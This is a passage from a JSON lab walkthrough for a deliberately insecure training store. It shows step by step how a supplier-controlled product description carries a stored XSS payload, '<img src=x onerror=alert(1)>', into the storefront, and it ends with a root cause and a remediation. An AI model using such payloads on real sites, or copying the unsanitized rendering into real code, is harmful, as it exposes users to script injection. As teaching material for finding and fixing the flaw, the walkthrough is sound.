      "request": "PATCH /supplier/products/SUP-1002 HTTP/1.1\nHost: 10.10.10.10:8091\nCookie: meridian_session=<SUPPLIER_SESSION>\nContent-Type: application/json\n\n{\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":\"SUP-1002\",\"name\":\"Wireless Headphones\",\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\",\"version\":2}}",
      "expected": "The supplier saves a newer product revision; version 2 is illustrative for a freshly reset lab. The response excerpt omits image_url and timestamps. The store has not synchronized it yet."
    },
    {
      "title": "Step 2. Identify the supplier revision awaiting import",
      "explanation": "Sign in to Super Insecure Tech Store as Shop Admin, open /integrations and select Refresh pending. Alternatively capture its authenticated API call.",
      "request": "GET /api/v1/admin/integrations/supplier/pending HTTP/1.1\nHost: 10.10.10.10:8090\nAuthorization: Bearer <ADMIN_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"pending\":[{\"id\":\"SUP-1002\",\"name\":\"Wireless Headphones\",\"description\":\"<img src=x onerror=alert(1)>\",\"price\":\"79.99\",\"version\":2}]}",
      "expected": "The pending list includes SUP-1002 because its supplier revision is newer than the version imported by the store. The excerpt omits optional metadata."
    },
    {
      "title": "Step 3. Import the supplier-controlled description",
      "explanation": "In Integrations click Update Pending Products. Observe the API request with Burp: the store retrieves data from the third-party feed and persists the modified description without sanitizing it.",
      "request": "POST /api/v1/admin/integrations/supplier/sync HTTP/1.1\nHost: 10.10.10.10:8090\nAuthorization: Bearer <ADMIN_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"updated\":1,\"details\":[{\"id\":\"SUP-1002\",\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\"}]}",
      "expected": "The import reports one updated supplier product (when only SUP-1002 is pending). The new HTML is stored as the product description, while the unit price stays 79.99."
    },
    {
      "title": "Step 4. Confirm stored XSS in the customer browser",
      "explanation": "First query the product to confirm its description includes the HTML. Then open /shop in a fresh browser tab and locate Wireless Headphones. A JSON string alone is not proof of JavaScript execution; the browser alert is the evidence.",
      "request": "GET /api/v1/products/1101 HTTP/1.1\nHost: 10.10.10.10:8090\n\nOpen http://10.10.10.10:8090/shop in the browser",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1101,\"name\":\"Wireless Headphones\",\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\"}}",
      "expected": "The product API returns the unescaped stored HTML, and the storefront renders it as HTML. The browser executes alert(1), displaying 1. The example product response includes only relevant fields."
    }
  ],
  "rootCause": "The store trusts a third-party product feed and persists its description as HTML, then the React storefront renders supplier-controlled values with dangerouslySetInnerHTML without sanitization.",
  "remediation": "Validate supplier payloads, render untrusted descriptions as escaped text (or sanitize with a strict HTML allowlist), and add defense-in-depth CSP. Keep price validation and other supplier integrity checks.",
  "afterFix": "After saving and synchronizing the same supplier description, GET /api/v1/products/1101 may return safe text or sanitized markup, but opening /shop must never execute JavaScript from that description."
}
};
